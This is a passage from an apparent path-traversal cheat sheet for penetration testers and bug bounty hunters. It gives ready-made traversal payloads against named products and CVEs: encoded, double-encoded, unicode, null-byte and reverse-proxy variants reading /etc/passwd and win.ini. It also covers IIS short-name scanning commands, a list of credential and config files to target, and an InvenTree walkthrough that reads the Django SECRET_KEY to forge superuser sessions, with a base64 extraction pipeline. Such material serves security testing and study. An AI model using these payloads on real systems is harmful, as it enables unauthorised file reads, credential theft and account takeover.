| Character | Encoded |
| --------- | ------- |
| `.`       | `%2e`   |
| `/`       | `%2f`   |
| `\`       | `%5c`   |

**Example:** IPConfigure Orchid Core VMS 2.0.5 - Local File Inclusion

```ps1
{{BaseURL}}/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e/etc/passwd
```

---

## Methodology — Double URL Encoding

Double URL encoding is the process of applying URL encoding twice to a string. In URL encoding, special characters are replaced with a % followed by their hexadecimal ASCII value. Double encoding repeats this process on the already encoded string.

| Character | Encoded |
| --------- | ------- |
| `.`       | `%252e` |
| `/`       | `%252f` |
| `\`       | `%255c` |

**Example:** Spring MVC Directory Traversal Vulnerability (CVE-2018-1271)

```ps1
{{BaseURL}}/static/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini
{{BaseURL}}/spring-mvc-showcase/resources/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini
```

---

## Methodology — Unicode Encoding

| Character | Encoded  |
| --------- | -------- |
| `.`       | `%u002e` |
| `/`       | `%u2215` |
| `\`       | `%u2216` |

**Example**: Openfire Administration Console - Authentication Bypass (CVE-2023-32315)

```js
{{BaseURL}}/setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp
```

---

## Methodology — Mangled Path

Sometimes you encounter a WAF which remove the `../` characters from the strings, just duplicate them.

```powershell
..././
...\.\
```

**Example:**: Mirasys DVMS Workstation <=5.12.6

```ps1
{{BaseURL}}/.../.../.../.../.../.../.../.../.../windows/win.ini
```

---

## Methodology — NULL Bytes

A null byte (`%00`), also known as a null character, is a special control character (0x00) in many programming languages and systems. It is often used as a string terminator in languages like C and C++. In directory traversal attacks, null bytes are used to manipulate or bypass server-side input validation mechanisms.

**Example:** Homematic CCU3 CVE-2019-9726

```js
{{BaseURL}}/.%00./.%00./etc/passwd
```

**Example:** Kyocera Printer d-COPIA253MF CVE-2020-23575

```js
{{BaseURL}}/wlmeng/../../../../../../../../../../../etc/passwd%00index.htm
```

---

## Methodology — Reverse Proxy URL Implementation

Nginx treats `/..;/` as a directory while Tomcat treats it as it would treat `/../` which allows us to access arbitrary servlets.

```powershell
..;/
```

**Example**: Pascom Cloud Phone System CVE-2021-45967

A configuration error between NGINX and a backend Tomcat server leads to a path traversal in the Tomcat server, exposing unintended endpoints.

```js
{{BaseURL}}/services/pluginscript/..;/..;/..;/getFavicon?host={{interactsh-url}}
```

---

## Exploit — IIS Short Name

The IIS Short Name vulnerability exploits a quirk in Microsoft's Internet Information Services (IIS) web server that allows attackers to determine the existence of files or directories with names longer than the 8.3 format (also known as short file names) on a web server.

* [irsdl/IIS-ShortName-Scanner](https://github.com/irsdl/IIS-ShortName-Scanner)

    ```ps1
    java -jar ./iis_shortname_scanner.jar 20 8 'https://X.X.X.X/bin::$INDEX_ALLOCATION/'
    java -jar ./iis_shortname_scanner.jar 20 8 'https://X.X.X.X/MyApp/bin::$INDEX_ALLOCATION/'
    ```

* [bitquark/shortscan](https://github.com/bitquark/shortscan)

    ```ps1
    shortscan http://example.org/
    ```

---

## Exploit — Java URL Protocol

Java's URL protocol when `new URL('')` is used allows the format `url:URL`

```powershell
url:file:///etc/passwd
url:http://127.0.0.1:8080
```

---

## Path traversal beyond ../

Think beyond `../`: absolute paths, encoded and double-encoded dots (`%2e%2e%2f`, `..%5c`), overlong UTF-8, platform separators (`..\` on Windows), null-byte truncation (`file.php%00.jpg`) and extension tricks (`file.php.jpg` where the app strips the last extension), archive/ZIP-slip entries, symlinks, and traversal reached through SSRF or a misconfigured reverse proxy. Best targets: `/etc/passwd`, `/proc/self/environ`, `/proc/self/cmdline`, app config (`.env`, `wp-config.php`, `WEB-INF/web.xml`, `appsettings.json`), SSH keys and cloud credential files. Chain file read into credential reuse to raise severity.

> Source: https://www.yeswehack.com/learn-bug-bounty/practical-guide-path-traversal-attacks

---

## Append traversal straight onto a static filename when the URL ends in .pdf or .jpg

If the URL points at a static file (`/onlineapp/rocketpreepay.pdf`), do not stop when query-parameter traversal fails. Append the traversal directly onto the filename with no separator: `/onlineapp/rocketpreepay.pdf../../../../../../etc/passwd` (also try `..%2f`, `%2e%2e/`, `%2e%2e%2f`, and a trailing `;`). The extension check passes because the path still ends in `.pdf`, while the filesystem normalises `file.pdf/../../..` back out of the directory. This shape on an Indian government e-recruitment portal returned `/etc/passwd`; try it on any handler that builds a path from the URL and validates only the extension.

> Source: https://medium.com/@bughuntar/a-short-tell-of-lfi-from-pdf-link-professor-the-hunter-43a8be853e

---

## Report-template tags as traversal sinks - and reading the Django SECRET_KEY turns file read into full auth bypass (CVE-2026-33531)

InvenTree (open-source Django inventory management, widely self-hosted) report engine - CVE-2026-33531 / GHSA-rhc5-7c3r-c769, patched in 1.2.6/1.3.0. Staff users upload HTML report templates that may use custom Django template tags; three tags - encode_svg_image(), asset() and uploaded_image() - take a filename argument, join it onto MEDIA_ROOT, call Path.resolve(), then read the file with NO bounds check: joinpath(filename).resolve() happily collapses ../ traversal, so the resolved path can point anywhere the process can read. Attack flow (note the privilege split): (1) a STAFF account uploads a template containing encode_svg_image("../../../...") via POST /api/report/template/ - the template is stored with a pk; (2) ANY authenticated user (not just staff) triggers POST /api/report/print/ {"template": pk, "items": [1]}; (3) WeasyPrint renders server-side, the tag reads the target file and base64-embeds it into the HTML; (4) download the generated PDF and extract: pdftotext output.pdf - | grep -o 'base64,[A-Za-z0-9+/=]*' | cut -d, -f2 | base64 -d. Confirmed reads: /etc/passwd, the Django secret_key.txt, and config.yaml (database credentials). The escalation that matters: the Django SECRET_KEY signs session cookies, password-reset tokens and CSRF tokens - reading it lets the attacker forge a valid session for ANY user including superusers, with no password and no email access. A read-only file disclosure becomes a full authentication bypass. Fix was two lines: after resolve(), require full_path.is_relative_to(settings.MEDIA_ROOT). Battery: (1) user-uploaded TEMPLATES (report/document/email/label generators) are traversal sinks - enumerate every template tag/filter/helper that accepts a filename or path argument and check for a POST-RESOLVE bounds check; joining user input onto a base path is NOT scoping it to that base; (2) split the privilege model: who can CREATE the template vs who can TRIGGER the render - a staff-only creation gate with an any-user trigger means one compromised staff account arms the exfiltration for every logged-in user; (3) once you have arbitrary file read on a Django app, go straight for the SECRET_KEY (secret_key.txt, settings.py, env files) - session forgery and reset-token generation turn read-only traversal into superuser impersonation, which is how you argue severity past 'just /etc/passwd'; (4) generated documents (PDFs) are exfil channels - base64 blobs embedded by render helpers decode back to the original file contents.

> Source: https://medium.com/@alonakirav/i-found-a-path-traversal-in-inventrees-report-engine-here-s-how-it-works-cve-2026-33531-02a8cee24d8c
